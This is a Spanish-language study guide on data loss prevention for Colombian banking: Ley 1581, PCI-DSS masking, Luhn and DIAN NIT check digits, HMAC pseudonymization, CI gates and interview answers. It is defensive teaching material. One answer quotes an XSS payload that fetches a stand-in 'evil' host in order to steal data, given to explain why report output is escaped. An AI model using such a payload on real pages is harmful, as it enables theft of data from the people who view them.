# Guía de Aprendizaje: DLP, Privacidad Bancaria (Ley 1581 & PCI-DSS v4.0) y Anonimización para ML

Esta guía resume los fundamentos técnicos, regulatorios y algorítmicos implementados en **`auditor-privacidad-pii-dlpscan`** para dominarlos en entrevistas técnicas de ciberseguridad, analítica y banca en Colombia (Bancolombia, Davivienda, Grupo Aval, Nu, fintechs, consultoras).

---

## 1. Marco Regulatorio en Colombia y Banca

### Ley 1581 de 2012 (Protección de Datos Personales — Habeas Data)
Es la ley estatutaria que regula el tratamiento de datos personales en Colombia, vigilada por la **Superintendencia de Industria y Comercio (SIC)** y reglamentada por el **Decreto 1377 de 2013**.

Principios clave que se conectan directamente con nuestro código:
- **Finalidad y Minimización:** Solo se deben conservar los datos estrictamente necesarios. Un modelo de predicción de fraude o fuga de clientes NO necesita la cédula ni el correo en texto claro: necesita señales de comportamiento y un token seudonimizado.
- **Seguridad (Art. 4 literal g):** Los responsables y encargados deben adoptar medidas técnicas, humanas y administrativas para evitar adulteración, pérdida, consulta o acceso no autorizado.
- **Clasificación de datos (Ley 1266 de 2008 y Ley 1581):**
  - *Públicos:* Estado civil, profesión, calidad de comerciante.
  - *Semiprivados:* Información financiera, crediticia, tributaria (NIT, cuenta bancaria, historial de pagos). Requieren autorización o mandato legal.
  - *Privados:* Correo personal, teléfono personal, dirección.
  - *Sensibles:* Datos biométricos, salud, orientación política o religiosa (requieren protección reforzada).

### PCI-DSS v4.0 (Payment Card Industry Data Security Standard)
Estándar obligatorio para cualquier entidad que almacene, procese o transmita datos de tarjetas de pago.
- **PAN (Primary Account Number):** El número de 13 a 19 dígitos de la tarjeta de crédito o débito.
- **Requisito 3 (Proteger los datos almacenados de la cuenta):**
  - Nunca almacenar datos sensibles de autenticación (CVV/CVC, banda magnética, PIN) tras la autorización.
  - Hacer ilegible el PAN donde sea que se almacene (cifrado fuerte, truncamiento o tokenización).
  - **Req 3.4 (Enmascaramiento al mostrar PAN):** Como máximo se pueden mostrar los **primeros 6 dígitos (BIN) y los últimos 4 dígitos** (en nuestro reporte mostramos solo `4 primeros + últimos 4`, p. ej. `4111-****-****-0017`, y en modo `mask` solo los últimos 4 `****-****-****-0017`).

### SARLAFT (Superintendencia Financiera de Colombia)
El Sistema de Administración del Riesgo de Lavado de Activos y de la Financiación del Terrorismo exige trazabilidad y reserva sobre productos financieros y cuentas bancarias. Exponer números de cuenta en bitácoras de soporte PQRS o archivos compartidos sin control vulnera tanto Ley 1581 como políticas internas de reserva bancaria.

---

## 2. Algoritmo de Luhn (Módulo 10) — Cero Falsos Positivos en PAN

Un error común de principiantes en DLP es detectar tarjetas de crédito únicamente con la expresión regular `\d{16}`. En un banco, existen millones de **números de orden, IDs de transacción, guías y folios de 16 dígitos** que dispararían alertas falsas todo el día (fatiga de alertas en el SOC).

El **algoritmo de Luhn** (ISO/IEC 7812) valida matemáticamente un candidato numérico en tiempo $O(n)$:

1. Limpiar espacios y guiones (`4532-0151-1283-0366` → `4532015112830366`).
2. Recorrer los dígitos de **derecha a izquierda** (índice 0 es el dígito de verificación a la derecha).
3. En cada posición **impar** (índices 1, 3, 5, ... desde la derecha), **duplicar** el dígito.
4. Si el resultado es mayor que `9`, restar `9` (equivalente a sumar sus dos dígitos, p. ej. `14 → 1 + 4 = 5 = 14 - 9`).
5. Sumar todos los dígitos resultantes.
6. El número es Luhn-válido si y solo si:
   $$\text{suma} \bmod 10 = 0$$

**Resultado en nuestro proyecto:** Al escanear `samples/`, el motor evaluó **268** secuencias numéricas con formato de tarjeta: detectó los **112 PANs válidos** y descartó automáticamente las **156 referencias de orden de 16 dígitos** con **0 falsos positivos**.

---

## 3. Algoritmo Oficial DIAN (Módulo 11) para el NIT Colombiano

En Colombia, el **NIT (Número de Identificación Tributaria)** emitido por la DIAN consta de una base numérica (usualmente 9 dígitos para personas jurídicas) seguida de un **Dígito de Verificación (DV)**.

La DIAN define una secuencia fija de **15 pesos primos** aplicados de **derecha a izquierda** sobre la base del NIT:

```python
DIAN_NIT_WEIGHTS = (3, 7, 13, 17, 19, 23, 29, 37, 41, 43, 47, 53, 59, 67, 71)
```

### Ejemplo verificado paso a paso: NIT `800.197.268-4` (DIAN)

Alineamos los dígitos de `800197268` de derecha a izquierda con los pesos primos:

| Posición (der → izq) | Dígito | Peso Primo DIAN | Producto |
| :---: | :---: | :---: | :---: |
| 1 | `8` | `3` | `24` |
| 2 | `6` | `7` | `42` |
| 3 | `2` | `13` | `26` |
| 4 | `7` | `17` | `119` |
| 5 | `9` | `19` | `171` |
| 6 | `1` | `23` | `23` |
| 7 | `0` | `29` | `0` |
| 8 | `0` | `37` | `0` |
| 9 | `8` | `41` | `328` |
| **Suma total** | | | **733** |

Ahora calculamos el residuo módulo 11:
$$r = 733 \bmod 11 = 7 \quad (\text{porque } 11 \times 66 = 726 \text{ y } 733 - 726 = 7)$$

Regla oficial DIAN para obtener el DV:
- Si $r \in \{0, 1\}$, entonces $\text{DV} = r$.
- Si $r \ge 2$, entonces $\text{DV} = 11 - r$.

Como $r = 7$, entonces $\text{DV} = 11 - 7 = \mathbf{4}$ → **`800.197.268-4` válido**.

En `src/validators.py`, `compute_dian_nit_dv()` e `is_valid_colombian_nit()` aplican exactamente esta fórmula, permitiendo rechazar códigos internos con formato `9 dígitos - dígito` que no corresponden a un NIT real.

---

## 4. Anonimización vs. Seudonimización (HMAC-SHA256) para Machine Learning

Una confusión frecuente es tratar anonimización y seudonimización como sinónimos. En analítica bancaria la diferencia es crítica:

| Característica | Enmascaramiento (`mask`) | Seudonimización (`HMAC-SHA256`) |
| :--- | :--- | :--- |
| **Ejemplo de salida** | `****-****-****-0017`, `[REDACTED_EMAIL]` | `PSEUDO_7e90a0498006` |
| **Reversibilidad** | Irreversible | Irreversible sin tabla de mapeo; determinística con la misma clave secreta |
| **¿Permite `JOIN` entre tablas?** | No (todos los correos quedan igual: `[REDACTED_EMAIL]`) | **Sí** (la misma cédula en CSV y en logs PQRS produce el mismo token) |
| **Caso de uso ideal** | Logs de soporte PQRS, reportes públicos, capturas para auditoría | Datasets de entrenamiento ML, Data Warehouses analíticos, feature stores |
| **Riesgo si se usa hash sin clave** | N/A | **Alto:** un SHA-256 plano de cédulas (10 dígitos) se rompe por fuerza bruta en segundos |

### ¿Por qué HMAC-SHA256 con clave secreta y NO SHA-256 plano?
El espacio de posibles cédulas colombianas (menos de $2 \times 10^9$ combinaciones) o números de celular colombianos (`3XX` = $10^8$ combinaciones) es demasiado pequeño. Si un atacante roba un dataset hasheado con `SHA256(cedula)` sin clave, puede precalcular una tabla arcoíris de todas las cédulas del país en pocos minutos y re-identificar a cada cliente.

Al usar **HMAC-SHA256** con una clave criptográfica de 256 bits (`secrets.token_bytes(32)` en modo demo; en producción almacenada en **AWS KMS / HashiCorp Vault / Azure Key Vault** con rotación periódica):
- Un atacante sin acceso al KMS no puede recalcular ni invertir los tokens `PSEUDO_<12hex>`.
- Además, nuestro código normaliza el formato antes del HMAC (`1.000.550.012` y `1000550012` → mismo token) y prefija el tipo de dato (`f"{pii_type}:{normalized}"`) para evitar colisiones entre categorías.

---

## 5. DLP en Pipelines DevSecOps (CI/CD)

El enfoque moderno de seguridad es **Shift-Left Security**: detectar fugas de PII *antes* de que un archivo o dataset suba a un repositorio Git, a un bucket S3 o a un ambiente de pruebas.

En este proyecto implementamos tres controles automatizados en `.github/workflows/ci.yml`:
1. **Quality Gate DLP (`--fail-on-critical`):** Devuelve código de salida `1` si se detecta cualquier PAN de tarjeta (PCI-DSS Req 3), deteniendo el pipeline automáticamente.
2. **Pruebas unitarias (`pytest`):** Validan los algoritmos Luhn, DIAN mod-11, detección de los 6 tipos PII, verificación de 0 fugas post-anonimización y protección anti-XSS en HTML.
3. **SAST con Bandit (`bandit -r src main.py -ll`):** Garantiza que el propio auditor no introduzca vulnerabilidades (cero claves quemadas en código, uso de `secrets` en lugar de `random`, cero `eval`/`exec`/`subprocess`, cero hashes débiles).

---

## 6. Nueve Preguntas y Respuestas de Entrevista Técnica

### 1. ¿Por qué un escáner DLP bancario no debería depender únicamente de expresiones regulares (regex)?
**Respuesta:** Porque los regex solo evalúan sintaxis, no validez semántica ni matemática. Un regex de 16 dígitos dispara cientos de falsos positivos sobre números de orden, referencias ACH/PSE o timestamps concatenados. Combinar regex con **validadores algorítmicos** (Luhn mod-10 para PANs, DIAN mod-11 para NITs) y **contexto estructural** (encabezados CSV o palabras clave como `CC` / `cuenta de ahorros`) reduce drásticamente el ruido en el SOC y eleva la precisión.

### 2. ¿Cuál es la diferencia práctica entre anonimización y seudonimización bajo principios de privacidad como Ley 1581 y GDPR?
**Respuesta:** La **anonimización** elimina o destruye de forma irreversible cualquier vínculo con la persona (p. ej. `[REDACTED_EMAIL]`), haciendo imposible re-identificar al titular incluso cruzando tablas. La **seudonimización** sustituye identificadores directos por un token determinístico (como `HMAC-SHA256`), permitiendo unir tablas de transacciones, PQRS y mora para modelos de ML sin exponer la identidad en claro; sin embargo, sigue requiriendo controles estrictos sobre la clave secreta porque con la llave o tabla de cruce podría re-asociarse.

### 3. ¿Por qué NO debes usar `hashlib.sha256(cedula)` sin sal o clave secreta para seudonimizar clientes en Colombia?
**Respuesta:** Porque las cédulas colombianas y los teléfonos móviles (`+57 3XX...`) pertenecen a un dominio numérico pequeño y acotado. Con una GPU moderna se pueden calcular los hashes SHA-256 de todos los números posibles en cuestión de segundos (ataque de diccionario / tabla arcoíris) y revertir todo el dataset. Usar **HMAC-SHA256** con una clave aleatoria de 256 bits gestionada en un KMS impide que un tercero genere la tabla sin poseer la clave.

### 4. ¿Qué exige PCI-DSS v4.0 Requisito 3 respecto a los números de tarjeta (PAN) en reportes y logs?
**Respuesta:** Exige que el PAN nunca se almacene ni registre en texto claro en logs de aplicación, tickets de soporte ni archivos de auditoría. Si debe mostrarse por necesidad de negocio (Req 3.4), solo pueden quedar visibles como máximo los **primeros 6 dígitos y los últimos 4 dígitos**; el resto debe estar enmascarado. Además, nuestro auditor aplica *Privacy-by-Design*: ni siquiera el JSON o HTML de hallazgos guarda jamás el PAN original.

### 5. ¿Cómo funciona el dígito de verificación del NIT en Colombia?
**Respuesta:** La DIAN usa un algoritmo módulo 11 con 15 pesos primos fijos (`3, 7, 13, 17, 19, 23, 29, 37, 41, 43, 47, 53, 59, 67, 71`) multiplicados de derecha a izquierda sobre los dígitos base del NIT. Se suma todo y se calcula `residuo = suma % 11`. Si el residuo es `0` o `1`, el DV es ese residuo; de lo contrario, el DV es `11 - residuo`. Implementarlo en el motor DLP evita confundir códigos internos con NITs corporativos reales.

### 6. ¿Por qué tu reporte HTML necesita escape anti-XSS si solo lee archivos internos CSV y logs?
**Respuesta:** Porque los datos provenientes de tickets PQRS o formularios de clientes son **entrada no confiable**. Un atacante puede enviar un reclamo con texto como `<script>fetch('https://evil/steal')</script>` dentro de una línea que también contenga un correo o cédula. Si el auditor inserta esa evidencia sin escapar (`html.escape(..., quote=True)`), el navegador del analista de seguridad que abra el reporte ejecutaría el script (XSS almacenado).

### 7. ¿Cómo llevarías este prototipo local a producción en un banco en AWS o Azure?
**Respuesta:** Lo desplegaría como un servicio event-driven: cada archivo cargado a un bucket de ingesta (p. ej. AWS S3 *landing zone*) dispararía una función Lambda o tarea contenedorizada que ejecuta el escáner DLP; si detecta PANs en claro, pone el objeto en cuarentena, envía alerta al SIEM/SOC y bloquea su paso a la zona *curated*. Para seudonimización analítica, la clave HMAC se recuperaría en memoria desde **AWS KMS / Secrets Manager** con IAM de mínimo privilegio y auditoría en CloudTrail.

### 8. ¿Qué es un Quality Gate DLP en CI/CD y cuándo conviene bloquear un pipeline?
**Respuesta:** Es una validación automatizada (`python main.py --scan-dir data/ --fail-on-critical`) que evalúa artefactos, fixtures de pruebas o datasets antes de hacer merge o despliegue. Conviene bloquear (`exit code 1`) ante hallazgos `CRITICAL` como PANs reales en archivos de prueba, y emitir alertas (`warning`) ante hallazgos de menor severidad o durante la fase inicial de adopción para no frenar innecesariamente a los equipos.

### 9. ¿Cómo demuestras a un auditor que tu proceso de anonimización realmente eliminó todas las fugas?
**Respuesta:** Con **verificación cerrada (closed-loop verification)**: inmediatamente después de generar el archivo enmascarado o seudonimizado, el pipeline ejecuta automáticamente el motor DLP sobre el archivo de salida y valida que el conteo residual sea exactamente **0 hallazgos (Puntaje 100/100, Calificación A)**, dejando evidencia trazable en `reports/resumen_dlp.json` y en pruebas automatizadas (`pytest`).
